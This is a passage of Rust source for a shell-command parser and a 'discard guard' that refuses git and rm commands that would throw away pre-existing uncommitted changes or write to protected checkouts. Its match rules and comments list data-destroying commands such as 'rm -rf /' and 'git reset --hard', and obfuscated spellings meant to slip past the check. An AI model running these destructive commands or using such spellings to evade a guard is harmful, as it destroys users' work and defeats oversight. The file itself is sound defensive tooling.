                // both, so `gi\<newline>t` is `git`.
                '\\' if self.peek(0) == Some('\n') => self.i += 1,
                '\\' => {
                    cur.push(c);
                    if let Some(n) = self.peek(0) {
                        cur.push(n);
                        self.i += 1;
                    }
                }
                // An ANSI-C string ends at the first quote no backslash
                // escapes, so `$'\''` does not close early here either.
                '$' if self.peek(0) == Some('\'') => {
                    cur.push(c);
                    cur.push('\'');
                    self.i += 1;
                    loop {
                        let Some(n) = self.peek(0) else {
                            self.opaque = true;
                            break;
                        };
                        self.i += 1;
                        cur.push(n);
                        if n == '\\' {
                            if let Some(e) = self.peek(0) {
                                cur.push(e);
                                self.i += 1;
                            }
                        } else if n == '\'' {
                            break;
                        }
                    }
                }
                '\'' => {
                    cur.push(c);
                    loop {
                        let Some(n) = self.peek(0) else {
                            self.opaque = true;
                            break;
                        };
                        self.i += 1;
                        cur.push(n);
                        if n == '\'' {
                            break;
                        }
                    }
                }
                '"' => self.double(nest, &mut out, &mut cur),
                '$' if self.peek(0) == Some('(') => {
                    self.i += 1;
                    self.sub(')', nest, &mut out, &mut cur);
                }
                // A process substitution expands to a `/dev/fd/N` path; the
                // word keeps that spelling so a shell or `source` given one
                // is known to read its script from the line.
                '<' | '>' if self.peek(0) == Some('(') => {
                    self.i += 1;
                    cur.push_str("/dev/fd/");
                    self.sub(')', nest, &mut out, &mut cur);
                }
                '`' => self.sub('`', nest, &mut out, &mut cur),
                '(' => {
                    if cur.split_whitespace().all(|w| RESERVED.contains(&w)) {
                        push_command(&mut out, &mut cur);
                        out.push(Piece::Open);
                        let inner = self.seq(Some(')'), nest + 1);
                        out.extend(inner);
                        out.push(Piece::Close);
                    } else {
                        self.opaque = true;
                        cur.push(c);
                    }
                }
                ')' => {
                    self.opaque = true;
                    push_command(&mut out, &mut cur);
                }
                '\n' => {
                    push_command(&mut out, &mut cur);
                    self.bodies();
                }
                ';' => push_command(&mut out, &mut cur),
                '|' => {
                    if matches!(self.peek(0), Some('|' | '&')) {
                        self.i += 1;
                    }
                    push_command(&mut out, &mut cur);
                }
                '&' => {
                    if self.peek(0) == Some('&') {
                        self.i += 1;
                        push_command(&mut out, &mut cur);
                    } else if cur.ends_with(['>', '<']) || self.peek(0) == Some('>') {
                        // `2>&1`, `&>file`: a redirection, not a separator.
                        cur.push(c);
                    } else {
                        push_command(&mut out, &mut cur);
                    }
                }
                '<' if self.peek(0) == Some('<') && self.peek(1) == Some('<') => {
                    self.i += 2;
                    cur.push_str("<<<");
                }
                '<' if self.peek(0) == Some('<') => {
                    self.i += 1;
                    cur.push_str("<<");
                    self.heredoc();
                }
                '#' if cur.is_empty() || cur.ends_with(char::is_whitespace) => {
                    while self.peek(0).is_some_and(|n| n != '\n') {
                        self.i += 1;
                    }
                }
                _ => cur.push(c),
            }
        }
        if end.is_some() {
            self.opaque = true;
        }
        push_command(&mut out, &mut cur);
        out
    }

    /// A double-quoted string: substitutions inside it still run.
    fn double(&mut self, nest: usize, out: &mut Vec<Piece>, cur: &mut String) {
        cur.push('"');
        while let Some(c) = self.peek(0) {
            self.i += 1;
            match c {
                '"' => {
                    cur.push(c);
                    return;
                }
                '\\' if self.peek(0) == Some('\n') => self.i += 1,
                '\\' => {
                    cur.push(c);
                    if let Some(n) = self.peek(0) {
                        cur.push(n);
                        self.i += 1;
                    }
                }
                '$' if self.peek(0) == Some('(') => {
                    self.i += 1;
                    self.sub(')', nest, out, cur);
                }
                '`' => self.sub('`', nest, out, cur),
                _ => cur.push(c),
            }
        }
        self.opaque = true;
    }

    /// Read a heredoc's delimiter; its body starts after the next newline.
    fn heredoc(&mut self) {
        let strip = self.peek(0) == Some('-');
        if strip {
            self.i += 1;
        }
        while matches!(self.peek(0), Some(' ' | '\t')) {
            self.i += 1;
        }
        let mut delim = String::new();
        let mut quoted = false;
        while let Some(c) = self.peek(0) {
            if c.is_whitespace() || matches!(c, ';' | '|' | '&' | ')' | '(' | '<' | '>') {
                break;
            }
            self.i += 1;
            if matches!(c, '\'' | '"' | '\\') {
                quoted = true;
            } else {
                delim.push(c);
            }
        }
        if delim.is_empty() {
            self.opaque = true;
            return;
        }
        self.heredocs.push((delim, strip, quoted));
    }

    /// Skip the bodies of the heredocs opened on the line just ended. An
    /// unquoted body expands `$(…)` and backticks, which this does not
    /// follow: such a body is opaque.
    fn bodies(&mut self) {
        for (delim, strip, quoted) in std::mem::take(&mut self.heredocs) {
            while self.i < self.s.len() {
                let start = self.i;
                while self.i < self.s.len() && self.s[self.i] != '\n' {
                    self.i += 1;
                }
                let line: String = self.s[start..self.i].iter().collect();
                if self.i < self.s.len() {
                    self.i += 1;
                }
                let line = if strip {
                    line.trim_start_matches('\t')
                } else {
                    line.as_str()
                };
                if line == delim {
                    break;
                }
                if !quoted && (line.contains("$(") || line.contains('`')) {
                    self.opaque = true;
                }
            }
        }
    }
}

/// The simple commands in `pieces`, substitutions included.
fn flatten(pieces: &[Piece]) -> Vec<String> {
    let mut out = Vec::new();
    for piece in pieces {
        match piece {
            Piece::Cmd(c) => out.push(c.clone()),
            Piece::Sub(inner) => out.extend(flatten(inner)),
            Piece::Open | Piece::Close => {}
        }
    }
    out
}

/// Toplevel lookups, one per directory per check: the whole check runs
/// under the policy-check route's bound.
#[derive(Default)]
struct Repos(std::collections::HashMap<PathBuf, Option<PathBuf>>);

impl Repos {
    fn top(&mut self, dir: &Path) -> Option<PathBuf> {
        self.0
            .entry(dir.to_path_buf())
            .or_insert_with(|| toplevel(dir))
            .clone()
    }
}

/// What a discarding git invocation can reach: every protected path, or the
/// pathspecs it names (an empty list reaches everything).
struct Reach {
    all: bool,
    paths: Vec<String>,
}

/// The discard guard (WI-1326): refuse a git
/// command or `rm` that would throw away a path that had uncommitted changes
/// when the session started. Only paths in the session's own repo count; a
/// git call whose repo cannot be resolved is taken to be the session's own,
/// and a part of the line this check cannot read that names git or rm
/// reaches every baseline path.
fn discard(policy: &SessionPolicy, calls: &Calls, repos: &mut Repos) -> Option<String> {
    let total = policy.discard_baseline.len();
    let refuse = |what: &str, hits: usize| {
        Some(format!(
            "refusing: discard guard: {what} would discard {hits} path(s) that had \
             uncommitted changes before this session started; name only files this \
             session changed"
        ))
    };
    if calls.blind_discard() {
        return refuse("a command this check cannot read", total);
    }
    if calls.git_internals {
        return refuse("a write to .git/config or .git/hooks", total);
    }
    let own = policy
        .workspace_path
        .as_deref()
        .map(|p| canonical(Path::new(p)));
    for call in &calls.calls {
        if call.rm {
            let hits = rm_hits(policy, call, own.as_deref(), repos);
            if hits > 0 {
                return refuse("rm", hits);
            }
            continue;
        }
        let args = git_args(&call.words);
        let Some(sub) = args.first() else {
            continue;
        };
        // A subcommand this reading cannot spell (`git restore${IFS}a.txt`,
        // `git $SUB a.txt`, `git {restore,x} a.txt`) may be any of them.
        let spelled = spelled(sub) && !call.aliased;
        let reach = if spelled {
            match discards(sub, &args[1..]) {
                Some(reach) => reach,
                None => continue,
            }
        } else {
            Reach {
                all: true,
                paths: Vec::new(),
            }
        };
        let dir = canonical(&git_dir(&call.words, &call.cwd));
        let top = if call.unreadable {
            None
        } else {
            repos.top(&dir)
        };
        if let (Some(top), Some(own)) = (&top, &own) {
            if top != own {
                continue;
            }
        }
        let root = top.or_else(|| own.clone()).unwrap_or_else(|| dir.clone());
        let unreadable = call.unreadable || reach.paths.iter().any(|p| !readable_spec(p));
        let hits = if reach.all || unreadable || reach.paths.is_empty() {
            total
        } else {
            let specs: Vec<String> = reach
                .paths
                .iter()
                .filter_map(|p| repo_relative(p, &dir, &root))
                .collect();
            baseline_hits(policy, &specs)
        };
        if hits > 0 {
            return refuse(&format!("git {}", label(sub)), hits);
        }
    }
    None
}

/// How long reading a repository's uncommitted changes may take for the
/// live discard guard. One that does not answer in time refuses the discard.
const STATUS_TIMEOUT: Duration = Duration::from_secs(2);

/// The discard guard for a session that has no tree of its own (WI-4056):
/// its directory was in no repository when it was settled. Each discarding
/// git call or `rm` is judged against the repository it acts on, with that
/// repository's uncommitted changes *now* as the baseline: none of them is
/// known to be the session's, so none may be thrown away. A repository with
/// no changes is never refused, so a fresh clone works as before.
///
/// What cannot be placed is judged against the repository `cwd` is in: a
/// part of the line this check cannot read, a write to `.git/config` or
/// hooks. A discarding git call whose repository the line hides (`GIT_DIR`,
/// `--git-dir`, an unfollowed `cd`) and that `cwd` does not place is
/// refused. A repository whose changes cannot be read in time refuses the
/// discard rather than allowing it.
fn discard_live(calls: &Calls, cwd: &Path, repos: &mut Repos) -> Option<String> {
    let here = repos.top(&canonical(cwd));
    let mut dirty: std::collections::HashMap<PathBuf, Option<Vec<String>>> =
        std::collections::HashMap::new();
    let mut judge = |root: &Path, calls: &Calls, repos: &mut Repos| -> Option<String> {
        let paths = dirty
            .entry(root.to_path_buf())
            .or_insert_with(|| live_changes(root))
            .clone();
        let Some(paths) = paths else {
            return Some(
                "refusing: discard guard: the repository's uncommitted changes could not be \
                 read, so this discard may throw some away; run it again"
                    .to_string(),
            );
        };
        if paths.is_empty() {
            return None;
        }
        let policy = SessionPolicy {
            discard_baseline: paths,
            workspace_path: Some(root.to_string_lossy().into_owned()),
            ..SessionPolicy::default()
        };
        discard(&policy, calls, repos)
    };
    if calls.blind_discard() || calls.git_internals {
        match &here {
            Some(here) => {
                if let Some(reason) = judge(here, calls, repos) {
                    return Some(reason);
                }
            }
            // Outside every repository, a discard this check cannot read
            // cannot be placed in one, so it may reach any.
            None if calls.blind_discard() && mentions(&calls.line, DISCARD_WORDS) => {
                return Some(
                    "refusing: discard guard: a command this check cannot read may discard \
                     uncommitted changes in a repository it cannot place; run it as a plain \
                     command with a literal -C"
                        .to_string(),
                );
            }
            None => {}
        }
    }
    for call in &calls.calls {
        let one = Calls {
            calls: vec![call.clone()],
            ..Calls::default()
        };
        let mut roots = Vec::new();
        if call.rm {
            if let Some(top) = repos.top(&canonical(&call.cwd)) {
                roots.push(top);
            }
            for operand in &call.words {
                let Some(word) = expand_home(operand) else {
                    continue;
                };
                let path = normalize(&resolve_dir(&word, &call.cwd));
                // The repository the entry is in, and the one it is the top
                // of (`rm -rf <clone>` deletes that clone's changes too).
                let places = [path.parent().map(Path::to_path_buf), Some(path.clone())];
                for place in places.into_iter().flatten() {
                    if let Some(top) = repos.top(&canonical(&place)) {
                        if !roots.contains(&top) {
                            roots.push(top);
                        }
                    }
                }
            }
        } else {
            let args = git_args(&call.words);
            let Some(sub) = args.first() else {
                continue;
            };
            if spelled(sub) && !call.aliased && discards(sub, &args[1..]).is_none() {
                continue;
            }
            if call.redirected {
                return Some(format!(
                    "refusing: discard guard: git {} names its repository in a way this \
                     check cannot read (GIT_DIR, --git-dir, --work-tree or an unfollowed \
                     cd), so it may discard uncommitted changes; run it with a literal -C",
                    label(sub)
                ));
            }
            // Not in a repository: git itself refuses it.
            if let Some(top) = repos.top(&canonical(&git_dir(&call.words, &call.cwd))) {
                roots.push(top);
            }
        }
        for root in roots {
            if let Some(reason) = judge(&root, &one, repos) {
                return Some(reason);
            }
        }
    }
    None
}

/// The paths with uncommitted changes in the repository at `root`, as the
/// workspace baseline reads them; `None` when git does not answer in time.
fn live_changes(root: &Path) -> Option<Vec<String>> {
    let status = git_output(
        root,
        &["status", "--porcelain=v1", "-z", "--untracked-files=normal"],
        STATUS_TIMEOUT,
    )?;
    let mut paths = crate::git::porcelain_paths(&status);
    paths.sort();
    paths.dedup();
    Some(paths)
}

/// How many baseline entries the repo-relative pathspecs reach.
fn baseline_hits(policy: &SessionPolicy, specs: &[String]) -> usize {
    policy
        .discard_baseline
        .iter()
        .filter(|entry| specs.iter().any(|spec| reaches(spec, entry)))
        .count()
}

/// How many baseline paths a plain `rm` reaches. Each operand is resolved on
/// its own — `~/` expanded, made absolute against the directory it was typed
/// in, its parent directory canonicalised (so a symlinked spelling of the
/// session's tree is the tree) — and only an operand that lands in the
/// session's own tree, or names a directory holding it, counts. An operand
/// that cannot be read counts as every path: a glob, an expansion, `~user`,
/// brace expansion, or a relative path after a `cd`. So `rm -rf build`, `rm
/// /tmp/scratch/x` and `rm -rf <own>/new_dir` pass, while `rm *.txt` (even
/// in a scratch directory) and `cd X && rm f` are refused whenever the
/// baseline is not empty.
fn rm_hits(policy: &SessionPolicy, call: &GitCall, own: Option<&Path>, repos: &mut Repos) -> usize {
    let total = policy.discard_baseline.len();
    if call.unreadable {
        return total;
    }
    // A session record always names its tree; without one, the repo the
    // command was typed in stands for it.
    let root = match own {
        Some(own) => own.to_path_buf(),
        None => {
            let dir = canonical(&call.cwd);
            repos.top(&dir).unwrap_or(dir)
        }
    };
    let mut specs = Vec::new();
    for operand in &call.words {
        let Some(word) = expand_home(operand) else {
            return total;
        };
        if word.contains(['*', '?', '[', '$', '`', '{']) {
            return total;
        }
        let path = Path::new(&word);
        if !path.is_absolute() && call.redirected {
            return total;
        }
        for target in rm_targets(&resolve_dir(&word, &call.cwd)) {
            if root.starts_with(&target) {
                // `rm -rf ..`, `rm -rf /`: the whole tree goes.
                return total;
            }
            if let Ok(rel) = target.strip_prefix(&root) {
                specs.push(rel.to_string_lossy().trim_end_matches('/').to_string());
            }
        }
    }
    baseline_hits(policy, &specs)
}

/// The paths an `rm` of `path` deletes, resolved: the entry itself in its
/// canonical parent (`rm link` removes the link, not what it points at),
/// and, when the operand ends in `/`, what it resolves to as well, since an
/// `rm -r link/` may follow it.
fn rm_targets(path: &Path) -> Vec<PathBuf> {
    let lexical = normalize(path);
    let mut out = Vec::new();
    match (lexical.parent(), lexical.file_name()) {
        (Some(parent), Some(name)) => out.push(canonical(parent).join(name)),
        _ => out.push(canonical(&lexical)),
    }
    if path.to_string_lossy().ends_with('/') {
        out.push(canonical(&lexical));
    }
    out
}

/// `~` and `~/…` with `$HOME` put in; any other word as it is. `None` for a
/// `~user` form, or `~` with no `$HOME`: a path this check cannot read.
fn expand_home(word: &str) -> Option<String> {
    let Some(rest) = word.strip_prefix('~') else {
        return Some(word.to_string());
    };
    if !(rest.is_empty() || rest.starts_with('/')) {
        return None;
    }
    let home = std::env::var("HOME").ok().filter(|h| !h.is_empty())?;
    Some(format!("{home}{rest}"))
}

/// Which discarding form `git <sub> <args>` is, if any. Mirrors gitguard's
/// `discard`, minus its staging rules. Options are read the way git's
/// parse-options reads them: a long option by any unique prefix (`--har` is
/// `--hard`), a short one anywhere in a cluster (`-qf`), up to a letter that
/// takes a value (`-bfix` is `-b fix`).
fn discards(sub: &str, args: &[String]) -> Option<Reach> {
    let opts = Opts::parse(sub, args);
    let paths = opts.paths.clone();
    let dashdash = opts.dashdash;
    let all = || {
        Some(Reach {
            all: true,
            paths: Vec::new(),
        })
    };
    let these = |paths: Vec<String>| Some(Reach { all: false, paths });
    let force = || opts.short('f') || opts.long("--force");
    // `--pathspec-from-file` (and `checkout-index --stdin`) read the paths
    // from a file or stdin: what they name is not on the line.
    if opts.long("--pathspec-from-file") || (sub == "checkout-index" && opts.long("--stdin")) {
        let staged_only =
            opts.safe(Some('S'), "--staged") && !(opts.short('W') || opts.long("--worktree"));
        match sub {
            "restore" if staged_only => return None,
            "rm" if opts.allow("--cached") => return None,
            "checkout" | "restore" | "rm" | "stash" | "checkout-index" => return all(),
            _ => {}
        }
    }
    match sub {
        // `git checkout-index -f` overwrites the working-tree file from the
        // index; `-a` every one. Without `-f` it leaves existing files.
        "checkout-index" => {
            if !force() {
                return None;
            }
            if opts.short('a') || opts.long("--all") {
                return all();
            }
            these(paths)
        }
        // `git mv -f <src> <dst>` overwrites the destination.
        "mv" => force().then_some(Reach { all: false, paths }),
        "checkout" => {
            if force() {
                return all();
            }
            if (opts.short('b') || opts.short('B') || opts.allow("--orphan")) && !dashdash {
                return None;
            }
            if dashdash {
                return these(after_dashdash(args));
            }
            // `git checkout <x>` is a branch switch, which git refuses over
            // local changes, or a path restore (`-m`/`--merge` re-creates
            // the file from the index): every word may be a path.
            (!paths.is_empty()).then_some(Reach { all: false, paths })
        }
        "restore" => {
            let staged = opts.safe(Some('S'), "--staged");
            let worktree = opts.short('W') || opts.long("--worktree");
            if staged && !worktree {
                return None; // unstages only; the working tree is left alone
            }
            these(paths)
        }
        "reset" => {
            (opts.long("--hard") || opts.long("--merge") || opts.long("--keep")).then_some(Reach {
                all: true,
                paths: Vec::new(),
            })
        }
        "clean" => {
            if opts.safe(Some('n'), "--dry-run") {
                return None;
            }
            force().then_some(Reach { all: false, paths })
        }
        "stash" => match paths.first().map(String::as_str) {
            None | Some("push") => these(paths.into_iter().skip(1).collect()),
            Some("save") => all(),
            // A bare `git stash -- <paths>` is a push.
            Some(_) if dashdash => these(after_dashdash(args)),
            _ => None,
        },
        // `git rm` deletes the working-tree file too unless `--cached`.
        "rm" => (!opts.allow("--cached")).then_some(Reach { all: false, paths }),
        "switch" => (force() || opts.long("--discard-changes")).then_some(Reach {
            all: true,
            paths: Vec::new(),
        }),
        // `git read-tree -u` with `-m`, `--reset` or `--prefix` updates the
        // working tree from the tree it reads (`--reset` over local
        // changes); `-n` only checks.
        "read-tree" => {
            let update = opts.short('u');
            let merges = opts.short('m') || opts.long("--reset") || opts.long("--prefix");
            let dry = opts.safe(Some('n'), "--dry-run");
            (update && merges && !dry).then_some(Reach {
                all: true,
                paths: Vec::new(),
            })
        }
        _ => None,
    }
}

/// A git subcommand's arguments as its parse-options reads them.
struct Opts {
    /// Long options, their `=value` cut off (`--source=x` is `--source`).
    longs: Vec<String>,
    /// Short option letters, every cluster taken apart up to the letter
    /// that takes a value.
    shorts: Vec<char>,
    /// Every option in the order given: `-x` for a short letter, the long
    /// name for a long one. A later option overrides an earlier one, so a
    /// safe flag is read from the last of its spellings and negations.
    order: Vec<String>,
    /// The positional words; everything after `--` among them.
    paths: Vec<String>,
    dashdash: bool,
}

impl Opts {
    fn parse(sub: &str, args: &[String]) -> Self {
        // The options of `sub` that take a value as the next word (or, for a
        // short one, the rest of its cluster).
        let (short_valued, long_valued): (&[char], &[&str]) = match sub {
            "checkout" => (
                &['b', 'B'],
                &["--orphan", "--conflict", "--pathspec-from-file"],
            ),
            "switch" => (
                &['c', 'C'],
                &["--create", "--force-create", "--orphan", "--conflict"],
            ),
            "restore" => (&['s'], &["--source", "--conflict", "--pathspec-from-file"]),
            "stash" => (&['m'], &["--message", "--pathspec-from-file"]),
            "clean" => (&['e'], &["--exclude"]),
            "reset" | "rm" => (&[], &["--pathspec-from-file"]),
            _ => (&[], &[]),
        };
        let mut out = Opts {
            longs: Vec::new(),
            shorts: Vec::new(),
            order: Vec::new(),
            paths: Vec::new(),
            dashdash: false,
        };
        let mut rest = args.iter();
        while let Some(arg) = rest.next() {
            if arg == "--" {
                out.paths.extend(rest.cloned());
                out.dashdash = true;
                break;
            }
            if let Some(long) = arg.strip_prefix("--") {
                let (name, value) = match long.split_once('=') {
                    Some((name, _)) => (format!("--{name}"), true),
                    None => (arg.clone(), false),
                };
                if !value && name.len() > 2 && long_valued.iter().any(|v| v.starts_with(&name)) {
                    rest.next();
                }
                out.order.push(name.clone());
                out.longs.push(name);
            } else if arg.len() > 1 && arg.starts_with('-') {
                for (i, letter) in arg[1..].char_indices() {
                    out.shorts.push(letter);
                    out.order.push(format!("-{letter}"));
                    if short_valued.contains(&letter) {
                        if i + letter.len_utf8() == arg.len() - 1 {
                            rest.next();
                        }
                        break;
                    }
                }
            } else {
                out.paths.push(arg.clone());
            }
        }
        out
    }

    fn short(&self, letter: char) -> bool {
        self.shorts.contains(&letter)
    }

    /// Whether a long option on the line is `name` or a prefix of it, as
    /// git takes it. An ambiguous prefix is an error in git, so counting it
    /// as `name` only ever refuses a command git would refuse too.
    fn long(&self, name: &str) -> bool {
        self.longs
            .iter()
            .any(|l| l.len() > 2 && name.starts_with(l.as_str()))
    }

    /// [`Opts::long`] for an option that makes the call safe: a later
    /// `--no-<name>` (by prefix) takes it back.
    fn allow(&self, name: &str) -> bool {
        self.safe(None, name)
    }

    /// Whether the safe option `name`, or its short spelling `letter`, is
    /// in force: given, and not taken back by a later `--no-<name>` (by
    /// prefix). The last spelling wins, so `-n --no-dry-run` is not a dry
    /// run and `--no-dry-run -n` is (WI-4001 round 5, blocker 2).
    fn safe(&self, letter: Option<char>, name: &str) -> bool {
        let on = |o: &String| {
            letter.is_some_and(|c| *o == format!("-{c}"))
                || (o.len() > 2 && !o.starts_with("--no-") && name.starts_with(o.as_str()))
        };
        let off = |o: &String| {
            o.strip_prefix("--no-")
                .is_some_and(|n| !n.is_empty() && name[2..].starts_with(n))
        };
        self.order
            .iter()
            .rev()
            .find(|o| on(o) || off(o))
            .is_some_and(on)
    }
}

fn after_dashdash(args: &[String]) -> Vec<String> {
    args.iter()
        .skip_while(|a| *a != "--")
        .skip(1)
        .cloned()
        .collect()
}

/// A git subcommand spelled as a plain word, not an expansion or pattern.
fn spelled(sub: &str) -> bool {
    sub.chars()
        .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_')
}

/// `sub` as a reason may name it: an unspelled word may hold a path, and a
/// reason never names one.
fn label(sub: &str) -> &str {
    if spelled(sub) {
        sub
    } else {
        "<unreadable subcommand>"
    }
}

/// A pathspec this reading can resolve: no glob, expansion, brace pattern
/// or pathspec magic.
fn readable_spec(spec: &str) -> bool {
    !spec.starts_with([':', '~']) && !spec.contains(['*', '?', '[', '$', '`', '{'])
}

/// `spec`, relative to `dir`, as a path relative to `root`; `""` is the
/// whole tree, and so is a directory above `root`. Its parent is
/// canonicalised, so a symlinked spelling of the tree is the tree. `None`
/// when it lies outside `root`.
fn repo_relative(spec: &str, dir: &Path, root: &Path) -> Option<String> {
    let path = normalize(&resolve_dir(spec, dir));
    let path = match (path.parent(), path.file_name()) {
        (Some(parent), Some(name)) => canonical(parent).join(name),
        _ => canonical(&path),
    };
    if root.starts_with(&path) {
        return Some(String::new());
    }
    let rel = path.strip_prefix(root).ok()?;
    Some(rel.to_string_lossy().trim_end_matches('/').to_string())
}

/// Whether the repo-relative pathspec `spec` reaches the baseline `entry`:
/// the same path, a directory holding it, or a file inside an untracked
/// directory entry (`scratch/`).
fn reaches(spec: &str, entry: &str) -> bool {
    let entry_path = entry.trim_end_matches('/');
    spec.is_empty()
        || spec == entry_path
        || entry_path.starts_with(&format!("{spec}/"))
        || (entry.ends_with('/') && spec.starts_with(entry))
}

/// The protected-checkout rule (WI-1326), only for a `worktree` session:
/// refuse a git write whose repo is a registered project's checkout and not
/// the session's own worktree. A repo lookup that fails is not protected, so
/// a broken git never refuses an ordinary command; but a write whose repo
/// the line hides (`GIT_DIR=`, `--git-dir`, `-C "$X"`, a `cd` this check
/// cannot follow) or that sits in a part of the line it cannot read is
/// refused, since it could be any checkout.
fn protected(policy: &SessionPolicy, calls: &Calls, repos: &mut Repos) -> Option<String> {
    let own = policy
        .workspace_path
        .as_deref()
        .map(|p| canonical(Path::new(p)));
    let checkouts: Vec<PathBuf> = policy
        .protected_checkouts
        .iter()
        .map(|p| canonical(Path::new(p)))
        .collect();
    let run_in = own
        .as_deref()
        .map_or_else(|| "the worktree".into(), |p| p.display().to_string());
    if calls.blind_write() {
        return Some(format!(
            "refusing: protected checkout: a git write this check cannot read may reach a \
             project checkout; run it as a plain command in {run_in}"
        ));
    }
    for call in &calls.calls {
        if call.rm {
            continue;
        }
        let args = git_args(&call.words);
        let Some(sub) = args.first() else {
            continue;
        };
        if spelled(sub) && !call.aliased && !git_write(sub, &args[1..]) {
            continue;
        }
        let sub = label(sub);
        if call.redirected {
            return Some(format!(
                "refusing: protected checkout: git {sub} names its repo in a way this check \
                 cannot read (GIT_DIR, --git-dir, --work-tree or an unfollowed cd); run it \
                 with a literal -C in {run_in}"
            ));
        }
        let Some(top) = repos.top(&canonical(&git_dir(&call.words, &call.cwd))) else {
            continue;
        };
        if own.as_ref() == Some(&top) || !checkouts.contains(&top) {
            continue;
        }
        return Some(format!(
            "refusing: protected checkout: git {sub} writes to a project checkout, not this \
             session's worktree; run it in {run_in}"
        ));
    }
    None
}

/// Whether `git <sub> <args>` writes to the repository or its work tree.
fn git_write(sub: &str, args: &[String]) -> bool {
    match sub {
        "commit" | "push" | "merge" | "rebase" | "reset" | "checkout" | "switch" | "restore"
        | "clean" | "add" | "rm" | "mv" | "cherry-pick" | "revert" | "am" => true,
        "stash" => !matches!(args.first().map(String::as_str), Some("list" | "show")),
        "branch" => args.iter().any(|a| {
            matches!(
                a.as_str(),
                "-d" | "-D" | "--delete" | "-m" | "-M" | "--move" | "-f" | "--force"
            )
        }),
        "worktree" => matches!(
            args.first().map(String::as_str),
            Some("remove" | "move" | "prune")
        ),
        _ => false,
    }
}

/// `path` with symlinks resolved when it exists, else with `.` and `..`
/// folded lexically, so a path and its canonical spelling compare equal.
fn canonical(path: &Path) -> PathBuf {
    std::fs::canonicalize(path).unwrap_or_else(|_| normalize(path))
}

fn normalize(path: &Path) -> PathBuf {
    use std::path::Component;
    let mut out = PathBuf::new();
    for part in path.components() {
        match part {
            Component::CurDir => {}
            Component::ParentDir => {
                out.pop();
            }
            other => out.push(other),
        }
    }
    out
}

/// The git subcommand: the first argument that is not a global option.
fn git_subcommand(words: &[String]) -> Option<String> {
    git_args(words).into_iter().next()
}

/// The arguments after git's global options.
fn git_args(words: &[String]) -> Vec<String> {
    match git_global_scan(words, false) {
        Ok(at) => words[at..].to_vec(),
        Err(_) => Vec::new(),
    }
}

/// git's global options that take their value as the next word (WI-5019).
const GIT_GLOBAL_SEPARATE_VALUE: &[&str] = &[
    "-C",
    "-c",
    "--attr-source",
    "--config-env",
    "--git-dir",
    "--namespace",
    "--super-prefix",
    "--work-tree",
];

/// git's global options that take their value after `=` (WI-5019).
const GIT_GLOBAL_INLINE_VALUE: &[&str] = &[
    "--attr-source",
    "--config-env",
    "--exec-path",
    "--git-dir",
    "--list-cmds",
    "--namespace",
    "--super-prefix",
    "--work-tree",
];

/// git's global options without a value (WI-5019). git matches global
/// options exactly, never by prefix.
const GIT_GLOBAL_FLAGS: &[&str] = &[
    "-P",
    "-h",
    "-p",
    "-v",
    "--bare",
    "--exec-path",
    "--glob-pathspecs",
    "--help",
    "--html-path",
    "--icase-pathspecs",
    "--info-path",
    "--literal-pathspecs",
    "--man-path",
    "--no-advice",
    "--no-lazy-fetch",
    "--no-optional-locks",
    "--no-pager",
    "--no-replace-objects",
    "--noglob-pathspecs",
    "--paginate",
    "--version",
];

/// The index in `words` (`words[0]` is git) of the first word after git's
/// global options, each value-taking option skipped with its value. Strict
/// (WI-5019): an unknown global option, a missing value, or a value that is
/// not a plain literal (holds the `\0` expansion marker) is an error.
/// Lenient: an unknown option is stepped over as a flag.
fn git_global_scan(words: &[String], strict: bool) -> Result<usize, String> {
    let mut i = 1;
    while let Some(arg) = words.get(i) {
        if arg == "--" {
            return Ok(i + 1);
        }
        if !arg.starts_with('-') {
            return Ok(i);
        }
        let value: Option<&str> = if GIT_GLOBAL_SEPARATE_VALUE.contains(&arg.as_str()) {
            i += 1;
            match words.get(i) {
                Some(v) => Some(v),
                None if strict => return Err(format!("{arg} has no value")),
                None => return Ok(i),
            }
        } else if let Some((name, v)) = arg
            .split_once('=')
            .filter(|(name, _)| GIT_GLOBAL_INLINE_VALUE.contains(name))
        {
            let _ = name;
            Some(v)
        } else if let Some(v) = arg.strip_prefix("-C").filter(|v| !v.is_empty()) {
            Some(v)
        } else if GIT_GLOBAL_FLAGS.contains(&arg.as_str()) {
            None
        } else if strict {
            return Err(format!("an unknown git option {arg}"));
        } else {
            None
        };
        // A directory may start with `$HOME` or `$PWD`, which `resolve_dir`
        // reads; any other expansion is not plain text.
        let dir_option =
            arg.starts_with("-C") || arg.starts_with("--git-dir") || arg.starts_with("--work-tree");
        let readable = |v: &str| {
            let rest = v
                .strip_prefix("\0$HOME")
                .or_else(|| v.strip_prefix("\0$PWD"))
                .filter(|_| dir_option)
                .unwrap_or(v);
            !rest.contains('\0')
        };
        if strict && value.is_some_and(|v| !readable(v)) {
            return Err(format!("the value of {arg} is not plain text"));
        }
        i += 1;
    }
    Ok(i)
}

/// The program's name, without its directory.
fn base(program: &str) -> &str {
    program.rsplit('/').next().unwrap_or(program)
}

/// One shell command, with the leading assignments and wrappers removed, split
/// into words.
fn command_words(simple: &str) -> Vec<String> {
    command_words_ext(simple).0
}

/// [`command_words`], and whether a wrapper hid what it runs (`env -S`,
/// `env -C`, a `sudo -s`/`-i` shell): the bool is true when the program left
/// is not the one that runs. Leading reserved words (`!`, `{`, `then`, `do`,
/// `time -p`, …) are stepped over like wrappers, so `if true; then git …`
/// and `! git …` are judged as the git call they hold.
fn command_words_ext(simple: &str) -> (Vec<String>, bool) {
    let (words, opaque, _) = command_words_assigning(simple);
    (words, opaque)
}

/// [`command_words_ext`], and the assignments it stepped over (`NAME=v`
/// before the program or after `env`), quotes removed.
fn command_words_assigning(simple: &str) -> (Vec<String>, bool, Vec<String>) {
    words_assigning(shell_words(simple))
}

/// [`command_words_assigning`] on words already split.
fn words_assigning(mut words: Vec<String>) -> (Vec<String>, bool, Vec<String>) {
    let mut opaque = false;
    let mut assigns = Vec::new();
    // Drop `n` words from the front, as long as one would be left.
    let drop = |words: &mut Vec<String>, n: usize| {
        let n = n.min(words.len());
        words.drain(..n);
    };
    loop {
        while words.len() > 1 && is_assignment(&words[0]) {
            assigns.push(words.remove(0));
        }
        match words.first().map(|w| base(w)) {
            Some("!" | "{" | "}" | "then" | "else" | "elif" | "do" | "if" | "while" | "until") => {
                drop(&mut words, 1);
            }
            Some("time") => {
                drop(&mut words, 1);
                while words.first().is_some_and(|w| w.starts_with('-')) {
                    words.remove(0);
                }
            }
            Some("sudo" | "doas") => {
                words.remove(0);
                while let Some(flag) = words.first().cloned() {
                    if !flag.starts_with('-') {
                        break;
                    }
                    words.remove(0);
                    if flag == "--" {
                        break;
                    }
